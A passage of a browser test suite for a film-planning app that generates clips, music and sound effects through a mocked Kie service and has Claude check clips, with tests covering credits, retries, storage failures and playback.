    await p.until(`filmState.film.themes[0].takes.length === 2 && filmState.film.themes[0].takes.every(t => t.state === 'ready' && t.saved && t.seconds === 2)`, 'the two versions', 20000);
    same([p.kie.created.length, p.kie.created[0]], [1, { model: 'ai-music-api/generate', input: { model: 'V6', instrumental: true, title: 'Amma', duration: 60, max_mode: false, custom_mode: true, style: 'Soft veena, instrumental, no vocals' } }], 'one request');
    same(await p.js('filmState.film.spent'), 12, 'credits of two versions');

    await press(p, `${places} .film-card`, '+ Room tone');
    await p.until(`!document.querySelector('${places} .film-make-sound').disabled`, 'the room tone button');
    await p.click(`${places} .film-make-sound`);
    await p.until(`filmState.film.places[0].tone.takes[0]?.seconds === 2`, 'the room tone', 20000);
    same([p.kie.created[1].model, p.kie.created[1].input.sound_loop], ['ai-music-api/sounds', true], 'the room tone loops');
    await p.shot('film-themes');

    // a second episode, and two shots in the first
    await press(p, '.film-tabs', 'Scenes and shots');
    await filmShots(p, [{ seconds: 3, action: 'The phone buzzes.' }, { seconds: 4, action: 'She looks up.' }]);
    await p.js(`(async () => { const film = filmState.film, second = filmNewEpisode(film.id, 'Part 2'), scene = filmNewScene('Again');
      scene.shots.push(Object.assign(filmNewShot(), { seconds: 4, action: 'The door.' }));
      second.scenes.push(scene); film.kind = 'series'; film.episodeIds.push(second.id); filmState.sums.set(second.id, filmSum(second));
      filmState.dirty.add(film).add(second); await filmSave(); filmRender(); })()`);

    // the theme is made once, and a cue in each episode uses it
    const useTheme = async () => {
      // it stays open from one episode to the next
      if (!await p.js(`document.querySelector('.film-soundfold').open`)) await p.click('.film-soundfold > summary');
      await p.until(`document.querySelector('.film-soundfold').open`, 'the fold');
      await p.click('.film-add-cue');
      await p.until(`!!document.querySelector('.film-cue')`, 'the cue');
      await field(p, '.film-cue', 'Music', 'Theme: Amma');
      await p.until(`document.querySelector('.film-cue .film-sound').hidden`, 'its own takes to be hidden');
    };
    await useTheme();
    await field(p, '.film-cue', 'To the end of shot', '1.2');
    same(await p.js(`(() => { const e = filmState.episode; return filmSoundPlan(filmState.film, e, filmPlayItems(filmState.film, e.scenes)).map(x => [x.from, x.to, x.loop]); })()`),
      [[0, 2, false], [0, 7, true]], 'the theme (two seconds long) and the room tone');
    await p.until(`document.querySelector('.film-cue').textContent.includes('The music lasts 2 s, and its shots 7 s.')`, 'the note on the cue');

    // the cue keeps its place when its shot is moved
    const cueAt = () => p.js(`(() => { const e = filmState.episode; return filmCueShots(e, e.audio.music[0]).map(s => s.action); })()`);
    await p.js(`(() => { const e = filmState.episode, first = e.scenes[0].shots[0]; e.audio.music[0].fromShotId = e.audio.music[0].toShotId = first.id; filmMoveShot(e.scenes[0], first.id, 1); filmTouch(e); filmRender(); })()`);
    same(await cueAt(), ['The phone buzzes.'], 'the cue after its shot moved');
    await p.until(`document.querySelector('.film-cue select option:checked') && [...document.querySelectorAll('.film-cue select')][1].selectedOptions[0].text.startsWith('1.2 ')`, 'the number of its shot');

    // deleting the last shot of a cue leaves the music on the others
    await p.js(`(() => { const e = filmState.episode, s = e.scenes[0]; e.audio.music[0].fromShotId = s.shots[0].id; e.audio.music[0].toShotId = s.shots[1].id;
      s.shots.push(Object.assign(filmNewShot(), { action: 'Gone soon.' })); e.audio.music[0].toShotId = s.shots[2].id; filmTouch(e); filmRender(); })()`);
    await p.until(`!!document.querySelector('.film-shot:nth-child(3)')`, 'the third shot');
    await p.click('.film-shot:nth-child(3) button[aria-label="Delete the shot"]');
    await p.until('filmState.episode.scenes[0].shots.length === 2', 'the shot to go');
    same((await cueAt()).length, 2, 'the cue after its last shot was deleted');

    // an effect that Kie cannot make costs nothing; a file of one's own costs nothing either
    await p.click('.film-add-effect');
    await p.until(`!!document.querySelector('.film-effect')`, 'the effect');
    await field(p, '.film-effect', 'What the sound is', 'A phone vibrating on wood');
    p.kie.failWith = 'the sound was refused';
    await p.until(`!document.querySelector('.film-effect .film-make-sound').disabled`, 'the effect button');
    await p.click('.film-effect .film-make-sound');
    await p.until(`filmState.episode.audio.effects[0].takes[0]?.state === 'failed'`, 'the failed effect', 20000);
    p.kie.failWith = '';
    same([p.kie.created.length, p.kie.created[2].input.sound_loop, await p.js('filmState.film.spent')], [3, false, 24], 'after a failed effect');
    await p.js(`(() => { const input = document.querySelector('.film-effect .film-sound input[type="file"]'), files = new DataTransfer();
      files.items.add(new File([filmWavBytes(new Float32Array(44100).fill(0.1), 44100)], 'latch.wav', { type: 'audio/wav' }));
      input.files = files.files; input.dispatchEvent(new Event('change')); })()`);
    await p.until(`filmState.episode.audio.effects[0].takes.length === 2`, 'the own file');
    same(await p.js(`(() => { const s = filmState.episode.audio.effects[0], t = filmPickedTake(s); return [t.modelKey, t.name, t.seconds, t.credits, !!t.blobId, filmState.film.spent]; })()`), ['file', 'latch.wav', 1, 0, true, 24], 'the own file');

    // Claude proposes, and nothing is added or made before a press
    answers(p, { music: [{ from_shot: 1, to_shot: 2, theme: 'Amma', name: 'The call', mood: 'a low drone' }], effects: [{ shot: 2, name: 'Buzz', prompt: 'A phone vibrating, close', offset: 0.5 }, { shot: 9, name: 'No', prompt: 'x', offset: 0 }], silence: [{ shot: 1, why: 'The ring must be heard.' }] });
    await p.js('filmShowScene(filmState.episode.scenes[0].id)');
    await p.until(`!!document.querySelector('.film-suggest-sound')`, 'the button in the scene');
    await p.click('.film-suggest-sound');
    await p.until(`document.querySelector('.film-ideas-sound').textContent.includes('No music at shot 1.1')`, 'the ideas');
    checkSchema(p.kie.claude.at(-1).output_config.format.schema);
    same(await p.js('[filmState.episode.audio.music.length, filmState.episode.audio.effects.length, filmState.episode.soundIdeas.effects.length]'), [1, 1, 1], 'before the press');
    await p.js(`document.querySelector('.film-soundfold').scrollIntoView()`);
    await p.shot('film-sound-ideas');
    await press(p, '.film-ideas-sound', 'Add the ticked');
    await p.until(`filmState.episode.audio.effects.length === 2`, 'the ticked to be added');
    same(await p.js('[filmState.episode.audio.music.length, filmState.episode.soundIdeas, filmState.episode.audio.music[1].themeId === filmState.film.themes[0].id]'), [2, null, true], 'the ideas in the film');
    await p.until(`[...document.querySelectorAll('.film-cue')][1]?.textContent.includes('An earlier cue still plays here.')`, 'two cues at once');

    // the other episode: the same theme, nothing new is made
    await filmSaved(p);
    await p.js(`filmGoEpisode(filmState.film.episodeIds[1])`);
    await useTheme();
    same([p.kie.created.length, await p.js('filmState.film.spent'), await p.js('filmUses(filmState.episode, "theme", filmState.film.themes[0].id)')], [3, 24, 1], 'a theme in two episodes is made and paid once');

    // Play has the music and the room tone, and everything is still there after a reload
    await filmSaved(p);
    await p.reload();
    await openFilmTab(p);
    await p.until('filmState.film.themes[0]?.takes.length === 2', 'the theme after a reload');
    await p.js(`filmGoEpisode(filmState.film.episodeIds[0])`);
    await p.js(`window.heard = new Set(); window.realPlay = HTMLMediaElement.prototype.play;
      HTMLMediaElement.prototype.play = function () { if (this.localName === 'audio') heard.add(this); return realPlay.apply(this, arguments); };`);
    await p.click('.film-board > summary');
    await p.until(`document.querySelector('.film-board').open`, 'the board');
    await p.click('.film-play-all');
    await p.until(`[...heard].some(a => a.loop && a.volume > 0 && a.volume <= 0.25) && [...heard].some(a => !a.loop && a.currentTime > 0)`, 'the room tone and the music');
    await p.click('.film-play-close');
    await p.until(`[...heard].every(a => a.paused)`, 'silence after closing');
    await p.size(390, 800, true);
    await p.js(`document.querySelector('.film-soundfold').open || document.querySelector('.film-soundfold > summary').click()`);
    await p.until(`!!document.querySelector('.film-cue')`, 'the cues on a phone');
    await p.js(`document.querySelector('.film-cue').scrollIntoView()`);
    await sleep(300);
    await p.shot('film-sound-phone');
    same(await p.js('document.documentElement.scrollWidth <= innerWidth'), true, 'nothing sticks out on a phone');
    same(p.kie.created.length, 3, 'tasks in all');
  },

  async 'film-takes'(p) {
    await smallFilm(p);
    await filmShots(p, [{ seconds: 4, action: 'The phone buzzes on the table.' }, { seconds: 3, action: 'The lamp goes out.' }, { seconds: 3, action: 'A door opens.' }]);
    await upload(p, card(1), 'start.png');
    await p.until('!!filmState.episode.scenes[0].shots[0].startFrame', 'the start frame');
    p.kie.finish = false;
    await p.click(`${card(1)} .film-open-editor`);
    assert(await p.js(`document.querySelector('.film-prompt').value.includes('phone buzzes')`), 'the prompt does not tell the shot');
    await p.click(`${card(1)} .film-send`);
    await p.until('filmState.episode.scenes[0].takes[0]?.taskId', 'the task of the take');
    assert((await sendAgain(p)).includes('being made'), 'a second press was not refused');
    same(p.kie.created.length, 1, 'tasks after two presses');
    const sent = JSON.stringify(p.kie.created[0]);
    assert(sent.includes('files.fake/upload') && sent.includes('phone buzzes'), 'the start frame and the prompt were not sent: ' + sent);
    await p.shot('film-take-waiting');
    await filmSaved(p);
    await p.reload();
    p.kie.finish = true;
    await takeIs(p, 0, 'ready');
    await p.until('filmState.episode.scenes[0].takes[0].saved', 'the file of the take');
    await openFilmTab(p);
    same(p.kie.created.length, 1, 'tasks after a reload');
    same(await p.js(`[filmState.film.spent, filmState.episode.scenes[0].takes[0].credits]`), [12, 12], 'credits counted');
    await p.click(`${card(1)} .film-approve`);
    same(await p.js(`filmState.episode.scenes[0].shots[0].approvedTakeId === filmState.episode.scenes[0].takes[0].id`), true, 'approved');
    await p.js(`dbGetAll('video_history').then(all => filmOnResult(all[0])).then(() => dbGetAll('video_history')).then(all => filmOnResult(all[0]))`);
    same(await p.js('filmState.film.spent'), 12, 'credits after the same result came again');
    await p.shot('film-take-ready');

    // Kie makes nothing: it is counted no more
    p.kie.failWith = 'the face was refused';
    await makeDraft(p, 2);
    await takeIs(p, 1, 'failed');
    same(await p.js('filmState.film.spent'), 12, 'credits after a failed task');
    p.kie.failWith = '';

    // the film cannot be saved: nothing is sent
    await p.js(`window.realTx = IDBDatabase.prototype.transaction; IDBDatabase.prototype.transaction = function (names, mode) { if (mode === 'readwrite' && [].concat(names).includes('episodes')) throw new DOMException('full', 'QuotaExceededError'); return realTx.apply(this, arguments); };`);
    await makeDraft(p, 2);
    await takeIs(p, 2, 'failed');
    same([p.kie.created.length, await p.js('filmState.film.spent')], [2, 12], 'tasks and credits when the film cannot be saved');
    await p.js('IDBDatabase.prototype.transaction = realTx');

    // the browser cannot record the job: nothing is sent
    p.expectErrors();
    await p.js(`window.realSet = Storage.prototype.setItem; Storage.prototype.setItem = function (k, v) { if (k === 'kie_pending_jobs') throw new Error('full'); return realSet.call(this, k, v); };`);
    await makeDraft(p, 2);
    await takeIs(p, 3, 'failed');
    same([p.kie.created.length, await p.js('filmState.film.spent')], [2, 12], 'tasks and credits with a full browser');
    await p.js('Storage.prototype.setItem = realSet');

    // the connection drops: it may have arrived, so it is not sent again
    p.kie.refuseNext.push('drop');
    await makeDraft(p, 2);
    await p.until(`loadJobs().some(j => j.unsure)`, 'the card that asks for the task');
    const spent = await p.js('filmState.film.spent');
    assert(spent > 12, 'an unclear clip is not counted: ' + spent);
    await filmSaved(p);
    await p.reload();
    await p.until('filmReady', 'the films');
    await sleep(400);
    await openFilmTab(p);
    same([p.kie.created.length, (await takes(p)).at(-1).state, await p.js('filmState.film.spent')], [3, 'waiting', spent], 'an unclear clip after a reload');

    // the record of the job is lost: the task is only collected
    p.kie.finish = false;
    await makeDraft(p, 3);
    await p.until('filmState.episode.scenes[0].takes[5]?.taskId', 'the task of the last take');
    await filmSaved(p);
    await p.js(`saveJobs([])`);
    await p.reload();
    p.kie.finish = true;
    await takeIs(p, 5, 'ready');
    same(p.kie.created.length, 4, 'tasks after the record of a job was lost');
  },

  async 'film-why'(p) {
    await smallFilm(p);
    await filmShots(p, [{ seconds: 3, action: 'One.' }]);
    p.expectErrors();
    await p.js(`window.realWait = waitForTask; waitForTask = () => Promise.reject(new Error('Kie did not answer.'))`);
    await makeDraft(p, 1);
    const says = text => p.until(`document.querySelector('${card(1)} .film-take-body')?.textContent.includes('${text}')`, 'the take to say: ' + text);
    await says('Kie did not answer.');
    await p.js(`waitForTask = () => Promise.reject(new Error('Still nothing.'))`);
    await press(p, `${card(1)} .film-take-body`, 'Check again');
    await says('Still nothing.');
    await p.js('waitForTask = realWait');
    await press(p, `${card(1)} .film-take-body`, 'Check again');
    await takeIs(p, 0, 'ready');
    same(p.kie.created.length, 1, 'tasks');
  },

  async 'film-saved'(p) {
    await smallFilm(p);
    await filmShots(p, [{ seconds: 3, action: 'One.' }, { seconds: 3, action: 'Two.' }]);
    await p.js(`setAutoCacheVideo(false)`);
    await makeDraft(p, 1);
    await takeIs(p, 0, 'ready');
    await p.until('filmState.episode.scenes[0].takes[0].saved && filmState.episode.scenes[0].takes[0].blobId', 'the clip to be saved although saving is off');
    p.expectErrors();
    p.kie.noFiles = true;
    await makeDraft(p, 2);
    await takeIs(p, 1, 'ready');
    same((await takes(p))[1].saved, false, 'a clip that could not be downloaded');
    await p.until(`document.querySelector('${card(2)} .film-take-body')?.textContent.includes('only on Kie')`, 'it to say that the clip is only on Kie');
    await filmSaved(p);
    p.kie.noFiles = false;
    await p.reload();
    await p.until('filmReady', 'the films');
    await p.until('filmState.episode.scenes[0].takes[1].saved', 'the clip to be saved at the next start');
    same(p.kie.created.length, 2, 'tasks');
  },

  async 'film-group'(p) {
    p.kie.video = await makeClip(p, { seconds: 10, cuts: [3.3, 5.6] });
    await smallFilm(p);
    await filmShots(p, [{ seconds: 3, action: 'A phone.', joinNext: true }, { seconds: 2.5, action: 'A lamp.', joinNext: true }, { seconds: 3, action: 'A door.' }]);
    await makeDraft(p, 3);
    await takeIs(p, 0, 'ready');
    await p.until('filmState.episode.scenes[0].takes[0].cuts[filmState.episode.scenes[0].shots[1].id].sure !== undefined', 'the cuts to be looked for', 30000);
    same(p.kie.created.length, 1, 'one task for three shots');
    const sent = JSON.stringify(p.kie.created[0]);
    assert(sent.includes('Shot 1 (') && sent.includes('Shot 3 ('), 'the shots are not in the prompt: ' + sent);
    const cuts = await p.js(`filmState.episode.scenes[0].shots.map(s => { const c = filmState.episode.scenes[0].takes[0].cuts[s.id]; return [c.in, c.out, c.sure]; })`);
    assert(cuts.every(c => c[2]) && Math.abs(cuts[1][0] - 3.3) < 0.15 && Math.abs(cuts[2][0] - 5.6) < 0.15, 'the cuts: ' + JSON.stringify(cuts));
    await sleep(300);   // the box is painted once more with the cuts
    await press(p, `${card(3)} .film-take-body`, 'Approve all shots');
    await p.until(`document.querySelectorAll('${card(3)} .film-approve.on').length === 3`, 'the three shots to show as approved');
    await p.shot('film-group');

    same(await p.js(`document.querySelectorAll('${card(3)} .film-span').length`), 3, 'pieces of the strip');
    const middle = 'filmState.episode.scenes[0].takes[0].cuts[filmState.episode.scenes[0].shots[1].id]';
    const out = await p.js(middle + '.out');
    await p.js(`document.querySelectorAll('${card(3)} .film-handle.out')[1].focus()`);
    for (let n = 0; n < 2; n++) {
      await p.js(`document.activeElement.dispatchEvent(new KeyboardEvent('keydown', { key: 'ArrowLeft', bubbles: true }))`);
      await sleep(150);
    }
    same(await p.js(`[${middle}.out, document.activeElement.classList.contains('film-handle')]`), [Math.round((out - 0.2) * 100) / 100, true], 'two presses of the arrow key, and the handle keeps the keyboard');
    const [x, y, per] = await p.js(`(() => { const handle = document.querySelectorAll('${card(3)} .film-handle.out')[1]; handle.scrollIntoView({ block: 'center' });
      const at = handle.getBoundingClientRect(), strip = handle.closest('.film-strip').getBoundingClientRect(); return [at.x + at.width / 2, at.y + at.height / 2, strip.width / 10]; })()`);
    const mouse = (type, to) => p.send('Input.dispatchMouseEvent', { type, x: to, y, button: 'left', buttons: 1, clickCount: 1 });
    await mouse('mousePressed', x);
    await mouse('mouseMoved', x - per);
    await mouse('mouseReleased', x - per);
    await p.until(`${middle}.out < ${out - 0.8}`, 'the end to be dragged one second back');
    await p.js(middle + '.out = ' + out + '; filmTouch(filmState.episode)');
    await sleep(300);   // the box is painted with the old end again

    await p.js(`document.querySelectorAll('${card(3)} .film-cut')[1].querySelector('button:last-child').dataset.alone = 1`);
    await p.click('[data-alone]');
    await p.click(`${card(3)} .film-send`);
    await takeIs(p, 1, 'ready');
    const second = JSON.stringify(p.kie.created[1]);
    assert(second.includes('files.fake/upload') && second.includes('A lamp') && !second.includes('A door'), 'one shot alone, from a still: ' + second);
    same(await p.js(`filmState.episode.scenes[0].shots.map(s => s.approvedTakeId === filmState.episode.scenes[0].takes[0].id)`), [true, true, true], 'the other take stays approved');
  },

  async 'film-final'(p) {
    await smallFilm(p);
    await filmShots(p, [{ seconds: 3, action: 'A phone.' }, { seconds: 3, action: 'A lamp.' }]);
    // the result comes while another film is open
    p.kie.finish = false;
    await makeDraft(p, 1);
    await p.until('filmState.episode.scenes[0].takes[0]?.taskId', 'the task of the take');
    const [filmId, episodeId] = await p.js('[filmState.film.id, filmState.episode.id]');
    await p.click('#filmNewBtn');
    p.kie.finish = true;
    await p.until(`filmGet('episodes', '${episodeId}').then(e => e.scenes[0].takes[0].state === 'ready')`, 'the take of the film that is not open');
    await p.js(`filmGo('${filmId}', '', { scene: '' }).then(() => filmShowScene(filmState.episode.scenes[0].id))`);
    await takeIs(p, 0, 'ready');
    same(await p.js('filmState.film.spent'), 12, 'credits of the film that was not open');
    await p.click(`${card(1)} .film-approve`);
    await p.until(`!document.querySelector('${card(1)} .film-final').disabled`, 'the 1080p button');
    await p.click(`${card(1)} .film-final`);
    await takeIs(p, 1, 'ready');
    assert(JSON.stringify(p.kie.created[1]).includes('task-1'), 'the final does not name the draft: ' + JSON.stringify(p.kie.created[1]));
    same(await p.js(`[filmState.film.spent, document.querySelector('${card(1)} .film-final').disabled]`), [24, true], 'credits, and the button after it was made');
    assert((await sendAgain(p, `, kind: 'final', from: scene.takes[0].id`)).includes('already'), 'a second 1080p was not refused');

    await makeDraft(p, 2);
    await takeIs(p, 2, 'ready');
    await p.js(`filmState.episode.scenes[0].takes[2].createdAt -= 15 * FILM_DAY; filmState.episode.scenes[0].shots[1].approvedTakeId = filmState.episode.scenes[0].takes[2].id; filmPaint()`);
    same(await p.js(`document.querySelector('${card(2)} .film-final').disabled`), true, 'a draft of 15 days');
    const refused = await p.js(`(() => { const scene = filmState.episode.scenes[0];
      return filmSend({ filmId: filmState.film.id, episodeId: filmState.episode.id, sceneId: scene.id, shotIds: [scene.shots[1].id], kind: 'final', from: scene.takes[2].id }).then(r => r.error); })()`);
    assert(refused.includes('14 days'), 'refused for another reason: ' + refused);
    same(p.kie.created.length, 3, 'tasks');
  },

  async 'film-scene'(p) {
    await smallFilm(p);
    await filmShots(p, [1, 2, 3, 4, 5].map(n => ({ seconds: 3, action: `Shot ${n}.` })));
    await p.click('.film-make-all');
    same(p.kie.created.length, 0, 'tasks without a limit');
    await p.click('.film-board > summary');
    await p.until(`document.querySelector('.film-board').open`, 'the board');
    await field(p, '.film-board', 'Credit limit', 10000);
    await field(p, '.film-board', 'Clips made at once', 2);
    p.kie.finish = false;
    await p.click('.film-make-all');
    await p.until('filmQueue.running === 2', 'two clips on their way');
    await sleep(1000);
    same([p.kie.created.length, p.asked.length], [2, 1], 'tasks at once, and questions asked');
    await p.shot('film-scene-board');
    p.kie.finish = true;
    await p.until('!filmQueue.on && filmState.episode.scenes[0].takes.filter(t => t.state === "ready").length === 5', 'all five clips', 30000);
    same(p.kie.created.length, 5, 'tasks');

    // no credits: what is made stays, and nothing more is sent
    p.expectErrors();
    await filmShots(p, [6, 7, 8].map(n => ({ seconds: 3, action: `Shot ${n}.` })));
    await field(p, '.film-board', 'Clips made at once', 1);
    p.kie.refuseNext.push(null, { status: 200, body: { code: 402, msg: 'Credits insufficient' } });
    await p.click('.film-make-all');
    await p.until('!filmQueue.on && !filmQueue.items.length && filmQueue.note', 'the queue to stop', 30000);
    same([p.kie.created.length, await p.js('filmState.film.spent')], [7, 72], 'tasks and credits after no credits');
    assert(!(await p.js('testToasts.join()')).includes('another tab'), 'the tab took its own saving for that of another tab');

    // the limit counts what is waiting, too
    const limit = await p.js('filmState.film.spent + filmCreditsFor(4, true)');
    await field(p, '.film-board', 'Credit limit', limit);
    await field(p, '.film-board', 'Clips made at once', 6);
    p.kie.finish = false;
    await p.click('.film-make-all');
    await p.until('!filmQueue.items.length', 'the queue to end', 20000);
    await sleep(1000);
    same(p.kie.created.length, 8, 'tasks within the limit');
    assert(await p.js('filmQueue.note.includes("limit")'), 'the limit is not named: ' + await p.js('filmQueue.note'));
  },

  async 'film-play'(p) {
    await smallFilm(p);
    await filmShots(p, [{ seconds: 1.5, action: 'A phone.' }, { seconds: 1, action: 'Words for the second shot.' }]);
    await makeDraft(p, 1);
    await takeIs(p, 0, 'ready');
    await p.click('.film-play-scene');
    await p.until(`document.querySelector('.film-stage video:not([hidden])')?.currentTime > 0.3`, 'the clip to play');
    same(await p.js(`[...document.querySelectorAll('.film-play-map rect')].map(r => r.classList.contains('on'))`), [true, false], 'the lit bar');
    await p.shot('film-play');
    await p.until(`document.querySelector('.film-play-label').textContent.startsWith('Shot 1.2')`, 'the next shot');
    assert(await p.js(`document.querySelector('.film-stage-text').textContent.includes('second shot')`), 'the words of a shot without a clip');
    await p.click('.film-bored');
    await p.click('.film-play-close');
    await p.until(`!document.querySelector('.film-play')`, 'Play to close');
    same(await p.js(`[!!document.querySelector('.film-play'), filmState.episode.scenes[0].played, filmState.episode.scenes[0].shots[1].bored]`), [false, true, true], 'after Play');
    assert(await p.js(`document.querySelector('${card(2)} .film-hints').textContent.includes('bored')`), 'no hint about it');
    await p.size(390, 800, true);
    await p.js(`document.querySelector('.film-take-card').scrollIntoView()`);
    await sleep(200);
    await p.shot('film-clips-phone');
    assert(await p.js(`document.querySelector('.film').scrollWidth <= innerWidth`), 'the film is wider than a phone');
  }
});

/* ---------- does the film hold? ---------- */
const seen = (flags = []) => ({ seen: 'A phone buzzes on the table.', flags });
const flag = more => ({ kind: 'hands', at: 0.5, sure: 'clear', problem: 'The hand has six fingers.', fix: 'five fingers on each hand', ...more });
const checked = p => p.until('!filmChecking.size', 'Claude to finish looking', 30000);

Object.assign(TESTS, {
  async 'film-clip-check'(p) {
    await smallFilm(p);
    await filmShots(p, [{ seconds: 3, action: 'A phone.' }, { seconds: 3, action: 'A lamp.' }, { seconds: 3, action: 'A door.' }], true);
    await p.js(`for (const view of filmState.film.places[0].views) view.refs = [filmState.film.cast[0].outfits[1].refs[0]]; filmTouch(filmState.film)`);
    answers(p, seen([flag(), flag({ kind: 'light', at: 1.5, sure: 'maybe', problem: 'The light jumps.' })]));
    await makeDraft(p, 1);
    await p.until('filmState.episode.scenes[0].takes[0]?.check', 'what Claude saw', 30000);
    await checked(p);
    same(p.kie.claude.length, 1, 'questions for one clip');
    const sent = JSON.stringify(p.kie.claude[0]);
    assert(sent.includes('the place \\"Living room\\", seen as'), 'no picture of the view: ' + sent.slice(0, 300));
    assert(sent.includes('Frame at ') && sent.includes('A phone.') && p.kie.claude[0].system.includes('You check one clip'), 'the stills, the shot and the rules were not sent');
    await p.until(`filmState.film.claudeCost > 0 && document.querySelector('${card(1)} .film-approve').textContent.includes('1 problem')`, 'the cost and the count of clear flags');
    await p.click(`${card(1)} .film-ignore`);
    await p.until(`!document.querySelector('${card(1)} .film-approve').textContent.includes('problem')`, 'the ignored flag not to count');
    await p.shot('film-flags');

    // a number that is being typed stays when the box is painted
    await p.js(`(() => { const input = document.querySelector('${card(1)} .film-cut input'); input.focus(); input.value = '0.7';
      filmState.episode.scenes[0].takes[0].check.seen = 'New words.'; filmPaint(); })()`);
    same(await p.js(`[document.activeElement.value, document.querySelector('${card(1)} .film-look').textContent.includes('New words.')]`), ['0.7', false], 'while it is typed');
    await p.js('document.activeElement.value = "0"; document.activeElement.blur()');
    await p.until(`document.querySelector('${card(1)} .film-look').textContent.includes('New words.')`, 'the box to be painted after the field');

    // the answer is kept, and not bought again
    await filmSaved(p);
    await p.reload();
    await p.until('filmReady', 'the films');
    await p.js(`filmSettle().then(() => filmCheckTake({ filmId: filmState.film.id, episodeId: filmState.episode.id, takeId: filmState.episode.scenes[0].takes[0].id }))`);
    await sleep(600);
    await checked(p);
    same([p.kie.claude.length, p.kie.created.length], [1, 1], 'questions and tasks after a reload');
    await openFilmTab(p);

    // "Check again": the ignored one stays ignored. Redo makes nothing by itself
    answers(p, seen([flag({ at: 0.9 })]));
    await p.click(`${card(1)} .film-look > .film-ask`);
    await p.until('filmState.episode.scenes[0].takes[0].check.flags.length === 1', 'the second look');
    await checked(p);
    same(await p.js('filmState.episode.scenes[0].takes[0].check.flags[0].ignored'), true, 'ignored after the second look');
    await p.click(`${card(1)} .film-ignore`);
    await p.until(`document.querySelector('${card(1)} .film-approve').textContent.includes('1 problem')`, 'the flag to count again');
    answers(p, { text: 'A phone, five fingers on each hand.' });
    await p.click(`${card(1)} .film-redo`);
    await p.click(`${card(1)} .film-fix`);
    await p.until(`document.querySelector('${card(1)} .film-prompt').value.includes('five fingers')`, 'the words Claude changed');
    await sleep(300);
    same(p.kie.created.length, 1, 'tasks after Redo');

    // the switch is off: nothing is asked, also for a clip that was on its way when it was switched off
    p.kie.finish = false;
    await makeDraft(p, 2);
    await p.until('filmState.episode.scenes[0].takes[1]?.taskId', 'the task of the second clip');
    await p.click('.film-board > summary');
    await p.click('.film-auto input');
    p.kie.finish = true;
    await takeIs(p, 1, 'ready');
    await sleep(1500);
    same(p.kie.claude.length, 3, 'questions with the switch off');

    // a check that fails is not tried again by itself, and the take stays usable
    await p.click('.film-auto input');
    p.expectErrors();
    answers(p, { status: 400, message: 'no such model' });
    await makeDraft(p, 3);
    await p.until('filmState.episode.scenes[0].takes[2]?.checkError', 'the error on the take', 30000);
    await checked(p);
    await p.js('filmSettle()');
    await sleep(800);
    same(p.kie.claude.length, 4, 'questions after an error');
    await p.click(`${card(3)} .film-approve`);
    same(await p.js(`filmState.episode.scenes[0].shots[2].approvedTakeId === filmState.episode.scenes[0].takes[2].id`), true, 'approved without a check');

    // without a Claude key nothing is asked, and the take is as good
    await p.js(`setAnthropicKey('')`);
    await makeDraft(p, 3);
    await takeIs(p, 3, 'ready');
    await sleep(800);
    same(p.kie.claude.length, 4, 'questions without a key');
  },

  async 'film-cuts'(p) {
    await smallFilm(p);
    await filmShots(p, [{ seconds: 3, action: 'A phone.', castIds: [] }, { seconds: 3, action: 'A lamp.' }]);
    await makeDraft(p, 1);
    await takeIs(p, 0, 'ready');
    await makeDraft(p, 2);
    await takeIs(p, 1, 'ready');
    await p.click('.film-cuts > summary');
    await p.until(`document.querySelectorAll('.film-pair img').length === 2 && [...document.querySelectorAll('.film-pair img')].every(i => i.naturalWidth)`, 'the two pictures of the cut', 30000);
    same(p.kie.claude.length, 0, 'questions with the switch off');
    await p.js(`filmState.film.autoCheck = true; filmTouch(filmState.film)`);
    answers(p, { flags: [{ kind: 'light', sure: 'clear', problem: 'The light turns blue.', fix: 'warm lamp light', whichShot: 'second' }] });
    await p.click(`${card(1)} .film-approve`);
    await sleep(400);
    same(p.kie.claude.length, 0, 'questions with one side approved');
    await p.click(`${card(2)} .film-approve`);
    await p.until(`document.querySelector('.film-join-row')?.textContent.includes('turns blue')`, 'what Claude found at the cut', 30000);
    await checked(p);
    await p.shot('film-cut');
    same(p.kie.claude.length, 1, 'questions for one cut');
    // approved again: the same two takes are not paid for again
    await p.click(`${card(2)} .film-approve`);
    await p.until(`!document.querySelector('${card(2)} .film-approve.on')`, 'the approval to be taken back');
    await p.click(`${card(2)} .film-approve`);
    await sleep(600);
    await checked(p);
    same(p.kie.claude.length, 1, 'questions after approving again');
    // a cut that changed is marked, and nothing is asked until a press
    await p.js(`(() => { const s = filmState.episode.scenes[0]; s.takes[0].cuts[s.shots[0].id].out = 1.2; filmTouch(filmState.episode); })()`);
    await p.until(`document.querySelector('.film-join-row').textContent.includes('changed since')`, 'the mark that it is out of date');
    same(p.kie.claude.length, 1, 'questions after the cut moved');
    answers(p, { flags: [] });
    await p.click('.film-join-row .film-ask');
    await p.until(`document.querySelector('.film-join-row').textContent.includes('found nothing')`, 'the second look', 30000);
    await p.click('.film-use-last');
    await p.until('!!filmState.episode.scenes[0].shots[1].startFrame', 'the start frame from the last picture', 30000);
    same(p.kie.created.length, 2, 'tasks');
  },

  async 'film-wall'(p) {
    await smallFilm(p);
    await p.js(`filmState.film.kind = 'series'; filmTouch(filmState.film)`);
    const [meena, room] = await p.js('[filmState.film.cast[0].id, filmState.film.places[0].id]');
    await filmShots(p, [{ seconds: 3, action: 'One.' }]);
    await makeDraft(p, 1);
    await takeIs(p, 0, 'ready');
    await p.click(`${card(1)} .film-approve`);
    // a second episode, made from the first one, with the same person
    await p.js(`(async () => {
      const first = filmState.episode, made = filmCopyEpisode(first, 'Two');
      const scene = made.scenes[0], take = { ...structuredClone(first.scenes[0].takes[0]), id: 'take_two', shotIds: [scene.shots[0].id], cuts: { [scene.shots[0].id]: { in: 0, out: 1, sure: true } } };
      scene.takes = [take];
      scene.shots[0].approvedTakeId = take.id;
      first.scenes[0].shots[0].castIds = ['${meena}'];
      scene.shots[0].castIds = ['${meena}'];
      filmState.film.episodeIds.push(made.id);
      filmState.sums.set(made.id, filmSum(made));
      filmState.dirty.add(filmState.film).add(made).add(first);
      await filmSave();
      filmRender();
    })()`);
    await p.click('.film-wall > summary');
    await field(p, 'body', 'Title of the episode', 'One');
    await p.js(`(() => { const pick = document.querySelector('.film-wall select'); pick.value = '${meena}'; pick.dispatchEvent(new Event('change')); })()`);
    await p.until(`document.querySelectorAll('.film-wall-shot').length === 2`, 'the shots of two episodes', 30000);
    same(await p.js(`[...document.querySelectorAll('.film-wall-shot b')].map(b => b.textContent)`), ['1 · 1.1', '2 · 1.1'], 'in the order of the film');
    await p.js(`document.querySelector('.film-wall-grid').scrollIntoView({ block: 'center' })`);
